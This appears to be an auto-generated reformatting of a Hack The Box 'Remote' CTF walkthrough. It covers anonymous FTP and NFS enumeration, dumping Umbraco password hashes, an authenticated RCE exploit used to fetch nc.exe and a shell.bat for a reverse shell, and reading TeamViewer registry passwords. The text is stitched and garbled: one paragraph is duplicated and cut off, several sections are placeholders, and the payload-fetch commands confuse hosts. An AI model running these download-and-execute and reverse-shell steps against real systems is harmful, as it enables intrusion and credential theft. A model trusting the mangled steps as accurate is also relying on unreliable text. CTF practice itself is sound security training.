# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BA54F355AC8C8FAD`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/Remote/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Remote/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, Recon port scan 21/tcp ftp Anonymous FTP login allowed 80/tcp http 111/tcp RPC 444/tcp SMB 2049/tcp NFS 5985/tcp http 47001/tcp http By checking the http services, only port 80 we can connect it, for port 5985 and port 47001 would refuse the connection. Firstly, we can check the ftp service because of allowed Anonymous login. When we login successfully, we would find we can find anything.I guess that would be permission denied and we need to get the valid user. Then we would check the web-services and by enumerate the existed pages, we can find something useful for us. http://{target_ip}/about-us/todo-list-for-the-starter-kit/ and another login page http://{target_ip}/umbraco/#/login Wappalyzer give us some information of this page, it is powered by Umbraco And from the source page we find For full functionality of Umbraco CMS it is necessary to enable JavaScript. By checking the ex

## Concept

1, Recon port scan 21/tcp ftp Anonymous FTP login allowed 80/tcp http 111/tcp RPC 444/tcp SMB 2049/tcp NFS 5985/tcp http 47001/tcp http By checking the http services, only port 80 we can connect it, for port 5985 and port 47001 would refuse the connection. Firstly, we can check the ftp service because of allowed Anonymous login. When we login successfully, we would find we can find anything.I guess that would be permission denied and we need to get the valid user. Then we would check the web-services and by enumerate the existed pages, we can find something useful for us. http://{target_ip}/about-us/todo-list-for-the-starter-kit/ and another login page http://{target_ip}/umbraco/#/login Wappalyzer give us some information of this page, it is powered by Umbraco And from the source page we find For full functionality of Umbraco CMS it is necessary to enable JavaScript. By checking the ex

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

wget, netcat, python, strings, file, openssl, crackmapexec, evil-winrm, pycryptodome

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
For v1:

- Use a custom grid editor for testimonials
- Integrated Analytics on pages
- Call To Action Button in the grid (with "Tag Manager" integration)
- Macro for fetching products (with friendly grid preview)
- Design Review (polish)
- Verify licenses of photos (Niels)

For vNext

- Swap text with uploaded logo(deleted)
- Nicer pickers of products and employees
- Custom Listview for products and employees
- Discus template on blog posts
- 404 template
- Member Login/Register/Profile/Forgot password
- Update default styling of grid header
- On a Blog post -> Share/Social (tweet this / facebook this)

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
showmount -e {target_ip}      

Export list for {target_ip}:
/site_backups (everyone)

sudo mount -t nfs {target_ip}:/site_backups /mnt/

Then we can get the backup file of this web-service, let's enumeratet the valid credit.

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
strings Umbraco.sdf | head

Administratoradminb8be16afba8c314ad33d812f22a04991b90e2aaa{"hashAlgorithm":"SHA1"}en-USf8512f97-cab1-4a4b-a49f-0a2054c47a1d
adminadmin@htb.localb8be16afba8c314ad33d812f22a04991b90e2aaa{"hashAlgorithm":"SHA1"}admin@htb.localen-USfeb1a998-d3bf-406a-b30b-e269d7abdf50
adminadmin@htb.localb8be16afba8c314ad33d812f22a04991b90e2aaa{"hashAlgorithm":"SHA1"}admin@htb.localen-US82756c26-4321-4d27-b429-1b5c7c4f882f

smithsmith@htb.localjxDUCcruzN8rSRlqnfmvqw==AIKYyl6Fyy29KA3htB/ERiyJUAdpTtFeTpnIk9CiHts={"hashAlgorithm":"HMACSHA256"}smith@htb.localen-US7e39df83-5e64-4b93-9702-ae257a9b9749-a054-27463ae58b8e
ssmithsmith@htb.localjxDUCcruzN8rSRlqnfmvqw==AIKYyl6Fyy29KA3htB/ERiyJUAdpTtFeTpnIk9CiHts={"hashAlgorithm":"HMACSHA256"}smith@htb.localen-US7e39df83-5e64-4b93-9702-ae257a9b9749
ssmithssmith@htb.local8+xXICbPe7m5NQ22HfcGlg==RF9OLinww9rd2PmaKUpLteR6vesD2MtFaBKe1zL5SXA={"hashAlgorithm":"HMACSHA256"}ssmith@htb.localen-US3628acfb-a62c-4ab0-93f7-5ee9724c8d32
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
First,we need to upload the nc.exe

python3 exploit.py -u admin@htb.local -p baconandcheese -i http://{target_ip} -c powershell.exe -a 'wget http://{target_ip}/nc64.exe -outfile C:/programdata/nc.exe'

Then we can just exec the bat or just exec the command

python3 exploit.py -u admin@htb.local -p baconandcheese -i http://{target_ip} -c powershell.exe -a 'wget http://{target_ip}/shell.bat -outfile C:/programdata/shell.bat

python3 exploit.py -u admin@htb.local -p baconandcheese -i http://{target_ip} -c "C:/programdata/shell.bat"

Finally, remember to open the netcat to handle the shell

Then we can get the user shell

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
There is a Metasploit module post/windows/gather/credentials/teamviewer_passwords. But since I like to avoid Meterpreter to see what’s going on under the hood, I’ll take a look at the source. There’s a list of registry keys, and the one that looks like version 7 is HKLM\SOFTWARE\WOW6432Node\TeamViewer\Version7. For each location, it looks for the following values:

OptionsPasswordAES
SecurityPasswordAES
SecurityPasswordExported
ServerPasswordAES
ProxyPasswordAES
LicenseKeyAES

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
cd HKLM:\software\wow6432node\teamviewer\version7

get-itemproperty -path .

StartMenuGroup            : TeamViewer 7
InstallationDate          : 2020-02-20
InstallationDirectory     : C:\Program Files (x86)\TeamViewer\Version7
Always_Online             : 1
Security_ActivateDirectIn : 0
Version                   : 7.0.43148
ClientIC                  : 301094961
PK                        : {191, 173, 42, 237...}
SK                        : {248, 35, 152, 56...}
LastMACUsed               : {, 005056B96DD8}
MIDInitiativeGUID         : {514ed376-a4ee-4507-a28b-484604ed0ba0}
MIDVersion                : 1
ClientID                  : 1769137322
CUse                      : 1
LastUpdateCheck           : 1704810710
UsageEnvironmentBackup    : 1
SecurityPasswordAES       : {255, 155, 28, 115...}
MultiPwdMgmtIDs           : {admin}
MultiPwdMgmtPWDs          : {357BC4C8F33160682B01AE2D1C987C3FE2BAE09455B94A1919C4CD4984593A77}
Security_PasswordStrength : 3
PSPath                    : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\wow6432node\teamviewer\vers
                            ion7
PSParentPath              : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\wow6432node\teamviewer
PSChildName               : version7
PSDrive                   : HKLM
PSProvider                : Microsoft.PowerShell.Core\Registry
```

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/Remote/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/Remote/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
